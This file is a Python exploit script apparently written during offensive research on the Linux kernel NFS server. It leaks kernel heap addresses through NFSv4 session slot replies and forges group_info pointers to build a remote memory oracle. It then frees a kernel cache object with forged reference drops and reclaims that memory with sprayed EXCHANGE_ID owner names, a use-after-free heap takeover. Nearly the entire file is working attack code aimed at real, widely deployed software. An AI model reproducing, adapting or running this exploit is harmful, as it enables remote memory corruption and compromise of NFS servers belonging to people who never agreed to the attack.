#!/usr/bin/env python3
"""o8_fake_gi.py -- memory oracle on a BLOCKED nfsd (auth.unix.gid served).

Route: svcauth_unix_set_client() replaces the request cred's group_info with
the server cache object for the request uid.  For uid 0, rpc.mountd
--manage-gids maps it to groups_alloc(1) = kmalloc-16 {usage, ngroups=1,
gid[0]=0}.  same_creds(rq, slot) then compares that cache object with the
group_info pointer G we forged into the slot cred: 11002 iff
G+4..G+7 == 1 and G+8..G+11 == 0 (uid/gid equal, principal both NULL).
That is a fixed-content oracle at an arbitrary chosen address G, remotely.

O8_PHASE=exp1  fixed oracle: leak A0 = cache(0).gi from the wire map, verify
               kcore {usage=2, ngroups=1, gid0=0}, then oracle(G=A0,uid=0)
               -> 11002, oracle(G=<ngroups=0 cache gi>,uid=0) -> 10076,
               oracle(G=A0,uid=1) -> 10076 (reference cache(1)={1,1}).
O8_PHASE=exp2  kmalloc-16 takeover: free A0 with exactly usage(A0) forged
               puts (arm_for gi=A0 + cachethis=0 store on the successor),
               reclaim with an EXCHANGE_ID owner name of length 16 (kmemdup ->
               kmalloc-16, persistent cl_name.data) whose bytes are
               {usage, ngroups=2, M0, M1}; then uid-0 requests return OUR
               bytes, so oracle(G) tests any address against a CHOSEN
               ngroups+gid pattern.  Remote-only validation: a second freed
               cache gi A1 reclaimed with the same bytes -> true; a third A2
               reclaimed with a different gid -> false.
"""
import json
import os
import struct
import sys
import time

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST",
                                                            "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT",
                                                               "2049"))
PHASE = os.environ.get("O8_PHASE", "exp1")
KC = os.environ.get("TF_KC", "0") in ("1", "yes", "true")
os.environ.setdefault("TF_QUIET", "0")
os.environ.setdefault("BOOT_ID", "o8%d" % int(time.time()))
os.environ.setdefault("TF_LIVE_JSONL",
                      "/tmp/o8_%s.jsonl" % os.environ["BOOT_ID"])
os.environ.setdefault("TF_PREFLIGHT", "0")
os.environ["TF_KC"] = "1" if KC else "0"
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

HERE = os.path.dirname(os.path.abspath(__file__))
for p in (HERE, os.path.dirname(HERE), os.path.join(HERE, "legacy")):
    if p not in sys.path:
        sys.path.insert(0, p)

import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402

TOP_OFF = 0xF60


def gread(addr, n=16):
    """(usage:int, ngroups:uint, gids tuple) at addr, or None."""
    try:
        raw = T.KCX.read(addr, n)
    except Exception:                                          # noqa: BLE001
        return None
    if not raw or len(raw) < 8:
        return None
    u, ng = struct.unpack_from("<iI", raw, 0)
    gids = []
    for k in range(min(ng, (n - 8) // 4)):
        gids.append(struct.unpack_from("<I", raw, 8 + 4 * k)[0])
    return u, ng, tuple(gids)


def plaus(addr):
    """A live kmalloc group_info: small positive usage, sane ngroups."""
    r = gread(addr, 8)
    if r is None:
        return None
    u, ng, _ = r
    return (1 <= u <= 0x10000 and 0 <= ng <= 16), r


def tag_gi64(gi, uid, gid, datalen=4096):
    """64-byte arm tag whose reply copy zeroes EVERY cred pointer.

    The 42-byte tag_short_gi leaves the reply tail (p32(1) + SEQUENCE op
    header) on Succ+0x30..0x3e, so cr_targ_princ/cr_gss_mech become
    0x0001000000000000 and free_svc_cred() kfree()s it (measured oops
    nfsd4_sequence_done+0xd8 / kfree+0x68).  A 64-byte tag covers
    Succ+7..0x46 (targ 0x30..0x37, gss 0x38..0x3f) with zeros; its tail
    starts at Succ+0x47 (sl_data), harmless."""
    t = bytearray(64)
    t[0] = 0xFA
    struct.pack_into("<I", t, 1, uid & 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, gid & 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, gi & 0xFFFFFFFFFFFFFFFF)
    struct.pack_into("<I", t, 57, datalen)
    struct.pack_into("<H", t, 61, 1)
    t[63] = 0x0E
    return bytes(t)


def forge_gi(ch, sid, w, t, gi, uid, gid, label):
    """ONE 64-byte store on w: successor t gets uid/gid/gi, all other cred
    pointers zero, sl_datalen=4096, flags 0x0e.  Free-safe and replayable."""
    st = ch.store(sid, w, tag_gi64(gi, uid, gid), label, succ_idx=t)
    if st not in Z.STORE_OK:
        raise Z.Abort("%s: forge -> %s" % (label, Z.status_name(st)))
    return st


def prime_uid(ch, sid, idx, uid, gid, gids, label):
    """cachethis=0 SEQUENCE on slot idx with a custom AUTH_UNIX cred."""
    cands = []
    t = ch.seqid.get((sid, idx))
    if t is not None:
        cands += [t, t + 1]
    cands += [1, 2, 3, 4, 5, 0]
    seen, out = set(), []
    for q in cands:
        if q not in seen:
            seen.add(q)
            out.append(q)
    st = None
    for q in out:
        st = ch.cn.sequence(sid, q, 0, idx, tag=b"",
                            cred=Z.cred_unix(uid, gid, list(gids),
                                             host=b"o8"),
                            label=label)[0]
        if st == Z.E_OK:
            ch.seqid[(sid, idx)] = (q + 1) & 0xFFFFFFFF
            return st, q
        if st not in (Z.E_MISORDERED, Z.E_FALSE_RETRY, Z.E_REPLAY_CACHE,
                      Z.E_REP_TOO_BIG_TO_CACHE):
            break
    return st, None


def main():
    if not T.KCX.on and KC:
        print("[!] kcore requested but unusable")
    print("[*] o8_fake_gi phase=%s %s:%d kc=%s"
          % (PHASE, HOST, PORT, T.KCX.on), flush=True)
    if PHASE == "exp2":
        try:
            return exp2()
        except Exception as exc:
            import traceback
            traceback.print_exc()
            T.rec("o8_error", phase="exp2", why=str(exc)[:300])
            return 3
    ch = T._new_chain()
    try:
        ch.fill96(why="before the o8 victim")
        sid = T.build_victim(ch, None, index=90)
        offmap, blob, info = T.wire_map(ch, sid)
        if offmap is None:
            raise RuntimeError("no wire map: %s" % (info,))
        ch.map_offsets(sid, offmap)
        ot = info.get("anchor_off")
        idx_of = {o: i for i, o in offmap.items()}
        top = idx_of.get(TOP_OFF)
        if top is None or ot is None:
            raise RuntimeError("map lacks top/anchor (%r)" % (info,))
        # 1. prime the TOP slot with uid 0: set_client maps it to cache(0)
        st, q = prime_uid(ch, sid, top, 0, 0, (), "o8_prime0")
        print("[*] prime uid0 on slot %d (off %#x) -> %s q=%s"
              % (top, TOP_OFF, Z.status_name(st), q), flush=True)
        T.rec("o8_prime0", slot=top, off=T.hx(TOP_OFF), status=st, seqid=q)
        if st != Z.E_OK:
            raise RuntimeError("uid0 prime failed")
        # 2. fresh leak through the lowest usable anchor pair
        succ = ch.succ_of(sid)
        pairs = [(w, t) for (w, t) in succ.items() if t is not None
                 and offmap.get(t) is not None]
        pairs.sort(key=lambda wt: offmap[wt[1]])
        T.rec("o8_pairs", n=len(pairs),
              head=[(w, t, T.hx(offmap[t])) for w, t in pairs[:6]])
        blob, w, t = None, None, None
        for w2, t2 in pairs:
            if offmap[t2] > TOP_OFF:
                continue
            try:
                b2, w, t = T.gradient_blob(ch, sid, offmap, offmap[t2])
                blob = b2
                break
            except (Z.Abort, Exception) as exc:                # noqa: BLE001
                T.rec("o8_anchor_fail", w=w2, t=t2, why=str(exc)[:100])
        if blob is None:
            raise RuntimeError("no fresh leak")
        # disarm the armed successor
        st_d, qd, _ = T.store_sweep(ch, sid, w, Z.build_disarm(),
                                    "o8_disarm", 1)
        T.rec("o8_disarm", w=w, t=t, status=st_d)
        A0 = None
        recs = {}
        for idx, oj in sorted(offmap.items(), key=lambda kv: kv[1]):
            if oj <= offmap[t]:
                continue
            r = T.parse_rec(blob, offmap[t], oj)
            if not r:
                continue
            recs[idx] = dict(off=oj, uid=r["uid"], gid=r["gid"], gi=r["gi"],
                             flavor=r["flavor"])
            if idx == top and r["uid"] == 0:
                A0 = r["gi"]
        T.rec("o8_recs", n=len(recs),
              items=[dict(idx=i, off=T.hx(v["off"]), uid=v["uid"],
                          gi=T.hx(v["gi"])) for i, v in
                     sorted(recs.items(), key=lambda kv: kv[1]["off"])])
        if not A0:
            raise RuntimeError("uid0 slot not in the leaked blob (%d recs)"
                               % len(recs))
        r0 = gread(A0, 16)
        print("[*] A0=cache(0).gi=%#x kcore usage=%s" % (A0, r0), flush=True)
        T.rec("o8_A0", addr=T.hx(A0), kc=r0)
        # 3. the fixed-content oracle (no free, no UAF)
        fw, ft = pick_pair(ch, sid, offmap, exclude={top})
        ok, stA = oracle_safe(ch, sid, fw, ft, A0, 0, 0, (),
                              label="o8_G_A0_u0")
        print("[*] oracle(G=A0, uid=0) -> %s (ok=%s)"
              % (Z.status_name(stA), ok), flush=True)
        # a cache gi with the WRONG content (victim uids are unknown to mountd
        # -> groups_alloc(0), ngroups=0) must be false
        wrong = next((v["gi"] for i, v in recs.items()
                      if i != top and v["gi"] and v["gi"] != A0), None)
        if wrong:
            ok2, stB = oracle_safe(ch, sid, fw, ft, wrong, 0, 0, (),
                                   label="o8_G_ng0_u0")
            print("[*] oracle(G=%#x ngroups0, uid=0) -> %s"
                  % (wrong, Z.status_name(stB)), flush=True)
        else:
            stB = None
        # uid 1 reference is {1,1}: A0 {1,0} must NOT match
        ok3, stC = oracle_safe(ch, sid, fw, ft, A0, 1, 0, (),
                               label="o8_G_A0_u1")
        print("[*] oracle(G=A0, uid=1) -> %s" % Z.status_name(stC), flush=True)
        res = dict(phase="exp1", A0=T.hx(A0), kc=list(r0) if r0 else None,
                   g_a0_u0=stA, g_wrong_u0=stB, g_a0_u1=stC,
                   oracle_ok=(stA == Z.E_REPLAY_CACHE
                              and stB == Z.E_FALSE_RETRY
                              and stC == Z.E_FALSE_RETRY))
        T.rec("o8_result", **res)
        print("[%s] %s" % ("PASS" if res["oracle_ok"] else "FAIL",
                           json.dumps(res)), flush=True)
        return 0 if res["oracle_ok"] else 2
    except Exception as exc:                                   # noqa: BLE001
        import traceback
        traceback.print_exc()
        T.rec("o8_error", phase=PHASE, why=str(exc)[:300])
        return 3


def pick_pair(ch, sid, offmap, exclude=()):
    """A mark-proven pair whose successor slot we may clobber."""
    succ = ch.succ_of(sid)
    for w, t in sorted(succ.items()):
        o = offmap.get(t)
        if t is None or o is None or o <= 0 or t in exclude or w in exclude:
            continue
        if offmap.get(w) is None:
            continue
        return w, t
    raise RuntimeError("no usable pair")



# ---------------------------------------------------------------- exp2
def setup_victim(ch):
    ch.fill96(why="before the o8 victim")
    sid = T.build_victim(ch, None, index=90)
    offmap, blob, info = T.wire_map(ch, sid)
    if offmap is None:
        raise RuntimeError("no wire map: %s" % (info,))
    ch.map_offsets(sid, offmap)
    return sid, offmap, info


def leak_map(ch, sid, offmap):
    """Arm the lowest proven pair, replay, return (recs, (w,t))."""
    succ = ch.succ_of(sid)
    pairs = sorted([(w, t) for w, t in succ.items() if t is not None
                    and offmap.get(t) is not None], key=lambda wt: offmap[wt[1]])
    blob = w = t = None
    for w2, t2 in pairs:
        if offmap[t2] > TOP_OFF:
            continue
        try:
            blob, w, t = T.gradient_blob(ch, sid, offmap, offmap[t2])
            break
        except Exception as exc:                               # noqa: BLE001
            T.rec("o8_anchor_fail", w=w2, t=t2, why=str(exc)[:100])
    if blob is None:
        raise RuntimeError("no fresh leak")
    st_d, _q, _x = T.store_sweep(ch, sid, w, Z.build_disarm(), "o8_disarm", 1)
    T.rec("o8_disarm", w=w, t=t, status=st_d)
    recs = {}
    for idx, oj in sorted(offmap.items(), key=lambda kv: kv[1]):
        if oj <= offmap[t]:
            continue
        r = T.parse_rec(blob, offmap[t], oj)
        if r:
            recs[idx] = dict(off=oj, uid=r["uid"], gid=r["gid"], gi=r["gi"])
    return recs, (w, t)


def free_gi(ch, sid, addr, plist, nputs, label):
    """EXACTLY nputs forged put_group_info(addr) (usage measured by kcore).

    The put executes inside nfsd4_sequence_done but its effect on a direct-map
    kcore read can lag (measured 4 s+); the refcount itself is decremented
    immediately, so the count is taken BEFORE the loop and no polling is
    used -- one extra put would decrement the SLUB freepointer."""
    hist, n = [], 0
    for k in range(nputs):
        w, t = plist[k % len(plist)]
        try:
            forge_gi(ch, sid, w, t, addr, 0x0BADF00D, 0,
                     "%s_a%d" % (label, k))
            st, _q, _try = T.free_slot(ch, sid, t, "%s_f%d" % (label, k))
        except Exception as exc:                               # noqa: BLE001
            T.rec("o8_put_fail", label=label, n=k, w=w, t=t,
                  why=str(exc)[:120])
            continue
        n += 1
        hist.append(dict(n=n, w=w, t=t, store=st))
        T.rec("o8_put", label=label, n=n, w=w, t=t, store=st)
    r = None
    for _k in range(20):
        time.sleep(0.15)
        r = plaus(addr)
        if r is None or not r[0]:
            break
    return hist, n, (None if r is None else list(r[1]))


def gid_content():
    """uid -> (ngroups, gids) as the SERVER's unix_gid cache reports it.

    Reads the cache's ug->gi: once A0 has been reclaimed with our 16-byte
    name the uid-0 line shows ngroups=2, gids=(M0,M1)."""
    import subprocess
    try:
        out = subprocess.check_output(
            ["sudo", "-n", "lxc-attach", "-n", "nfsd", "--", "cat",
             "/proc/net/rpc/auth.unix.gid/content"], stderr=subprocess.DEVNULL,
            timeout=20).decode("ascii", "replace")
    except Exception:                                          # noqa: BLE001
        return None
    res = {}
    for ln in out.splitlines():
        ln = ln.strip()
        if not ln or ln.startswith("#"):
            continue
        try:
            head, rest = ln.split(":", 1)
            uid, cnt = head.split()
            gids = tuple(int(x) for x in rest.split())
            res[int(uid)] = (int(cnt), gids)
        except ValueError:
            continue
    return res


def oracle_safe(ch, sid, w, t, G, uid, gid, gids, label="oracle"):
    """T.oracle's two-store arm (the 42-byte tag is REQUIRED: the replayed
    wire status is (taglen<<8)|tag[0] == (42<<8)|0xFA == 11002), then a
    64-byte build_disarm on the SAME writer to zero the reply-tail poison
    left on cr_targ_princ/cr_gss_mech (else the next free_svc_cred of that
    slot kfree()s 0x0001000000000000)."""
    T.arm_for(ch, sid, w, t, G, uid, gid, label + "_f")
    cred = Z.cred_unix(uid, gid, sorted(gids), host=b"o8b")
    st, body, full = T.replay(ch, sid, t, cred=cred, label=label)
    out = True if st == Z.E_REPLAY_CACHE else (
        False if st == Z.E_FALSE_RETRY else None)
    if out is None:
        T.rec("o8_oracle_odd", label=label, status=st,
              body_hex=(body[:32].hex() if body else ""))
    try:
        T.store_sweep(ch, sid, w, Z.build_disarm(), label + "_d", 1)
    except Exception:                                          # noqa: BLE001
        pass
    T.rec("oracle", label=label, G=T.hx(G), uid=uid, gid=gid,
          ngids=len(gids), status=st, name=Z.status_name(st), match=out)
    return out, st


def spray_names(ch, p12, addrs, tries=48):
    """EXCHANGE_ID owner names of length 16 (kmemdup -> kmalloc-16)."""
    landed = {}
    socks = list(getattr(ch, "socks", [])) or [ch.cn.t]
    for i in range(tries):
        u = int.from_bytes(os.urandom(3), "little") | 0x00100000
        name = struct.pack("<i", u & 0x7FFFFFFF) + p12
        try:
            T.xid(socks[i % len(socks)], name, label="o8name")
        except Exception as exc:                               # noqa: BLE001
            T.rec("o8_spray_fail", i=i, why=str(exc)[:100])
            continue
        for a in addrs:
            if a in landed:
                continue
            try:
                raw = T.KCX.read(a, 16)
            except Exception:                                  # noqa: BLE001
                raw = None
            if raw == name:
                landed[a] = name
                T.rec("o8_landed", addr=T.hx(a), name=name.hex(), spray=i + 1)
        if len(landed) == len(addrs):
            break
    T.rec("o8_spray", landed=[T.hx(a) for a in landed], want=len(addrs))
    return landed


def exp2():
    ch = T._new_chain()
    sid, offmap, info = setup_victim(ch)
    idx_of = {o: i for i, o in offmap.items()}
    targets = [(TOP_OFF, 0), (0xF00, 1), (0xEA0, 65534)]
    tinfo = {}
    for off, uid in targets:
        idx = idx_of.get(off)
        if idx is None:
            continue
        st, q = prime_uid(ch, sid, idx, uid, 0, (), "o8_prime%d" % uid)
        T.rec("o8_prime", uid=uid, slot=idx, off=T.hx(off), status=st, seqid=q)
        if st == Z.E_OK:
            tinfo[idx] = uid
    print("[*] primed uid slots %s" % tinfo, flush=True)
    recs, anchor = leak_map(ch, sid, offmap)
    A = {}
    for idx, uid in tinfo.items():
        r = recs.get(idx)
        if r and r["uid"] == uid:
            A[uid] = r["gi"]
    T.rec("o8_gis", A={str(k): T.hx(v) for k, v in A.items()})
    print("[*] leaked cache gis: %s"
          % {k: hex(v) for k, v in A.items()}, flush=True)
    if 0 not in A:
        raise RuntimeError("no uid0 cache gi in the leak")
    for uid, addr in A.items():
        r = gread(addr, 16) if T.KCX.on else None
        T.rec("o8_gi_kc", uid=uid, addr=T.hx(addr), kc=r)
        print("[*] cache(%d).gi=%#x kcore=%s" % (uid, addr, r), flush=True)
    # free pairs: avoid primed slots and the anchor successor
    used = set(tinfo) | {anchor[1], anchor[0]}
    plist = []
    succ = ch.succ_of(sid)
    for w, t in sorted(succ.items(), key=lambda kv: offmap.get(kv[1], 1 << 30)):
        if t is None or t in used or w in used:
            continue
        if offmap.get(w) is None or offmap.get(t) is None:
            continue
        plist.append((w, t))
    if len(plist) < 2:
        raise RuntimeError("not enough free pairs")
    # free A0 and A1 (each needs usage(A) forged puts)
    freed = {}
    nputs_env = int(os.environ.get("O8_PUTS", "2"))
    for uid in (0, 1):
        addr = A.get(uid)
        if addr is None:
            continue
        if T.KCX.on:
            r = plaus(addr)
            if r is None or not r[0]:
                raise RuntimeError("cache(%d) not live before free" % uid)
            u = r[1][0]
        else:
            u = nputs_env
        pl = plist[:1] if uid == 0 else plist[1:2]
        hist, n, after = free_gi(ch, sid, addr, pl, u, "o8free%d" % uid)
        freed[uid] = dict(addr=addr, puts=n, hist=hist, usage0=u, after=after)
        print("[*] free cache(%d) addr=%#x usage0=%d puts=%d after=%s"
              % (uid, addr, u, n, after), flush=True)
    p12 = struct.pack("<II", 2, 0x41414141) + struct.pack("<I", 0x42424242)
    want = [u for u in (0, 1) if u in A]
    fw, ft = plist[2] if len(plist) > 2 else plist[0]
    print("[*] spray 16-byte names p12=%s for uids %s; oracle-driven"
          % (p12.hex(), want), flush=True)
    landed = {}
    socks = list(getattr(ch, "socks", [])) or [ch.cn.t]
    trial = int(os.environ.get("O8_NAMES", "96"))
    st1 = None
    for i in range(trial):
        u = int.from_bytes(os.urandom(3), "little") | 0x00100000
        name = struct.pack("<i", u & 0x7FFFFFFF) + p12
        try:
            T.xid(socks[i % len(socks)], name, label="o8name")
        except Exception as exc:                               # noqa: BLE001
            T.rec("o8_spray_fail", i=i, why=str(exc)[:100])
        if (i + 1) % 4:
            continue
        if T.KCX.on:
            c = gid_content() or {}
            T.rec("o8_content", i=i + 1,
                  seen={str(u2): c.get(u2) for u2 in want})
        if 1 in A:
            _o, st1 = oracle_safe(ch, sid, fw, ft, A[1], 0, 0, (),
                                  label="o8_take_A1_%d" % (i + 1))
            if st1 == Z.E_REPLAY_CACHE:
                landed = {u2: A[u2] for u2 in want}
                break
    T.rec("o8_spray", n=trial, landed=sorted(landed), want=want)
    print("[*] oracle(A1) drove reclaim: landed=%s" % sorted(landed),
          flush=True)
    if 1 not in landed:
        T.rec("o8_result", phase="exp2", ok=False, why="A1 not reclaimed")
        print("[FAIL] A1 not reclaimed with our bytes", flush=True)
        return 2
    ok0, st0 = oracle_safe(ch, sid, fw, ft, A[0], 0, 0, (),
                           label="o8_take_A0")
    W = next((v["gi"] for i, v in recs.items()
              if i not in tinfo and v["gi"]), None)
    stw = None
    if W:
        okw, stw = oracle_safe(ch, sid, fw, ft, W, 0, 0, (),
                               label="o8_take_W")
        print("[*] oracle(G=%#x ngroups0, uid=0) -> %s"
              % (W, Z.status_name(stw)), flush=True)
    res = dict(phase="exp2", A0=T.hx(A[0]),
               A0_landed=0 in landed,
               puts0=freed.get(0, {}).get("puts"),
               g_a0_u0=st0, g_a1_u0=st1, g_w=stw,
               ok=(st0 == Z.E_REPLAY_CACHE and
                   (st1 is None or st1 == Z.E_REPLAY_CACHE) and
                   (W is None or stw == Z.E_FALSE_RETRY)))
    T.rec("o8_result", **res)
    print("[%s] %s" % ("PASS" if res["ok"] else "FAIL", json.dumps(res)),
          flush=True)
    return 0 if res["ok"] else 2


if __name__ == "__main__":
    sys.exit(main())
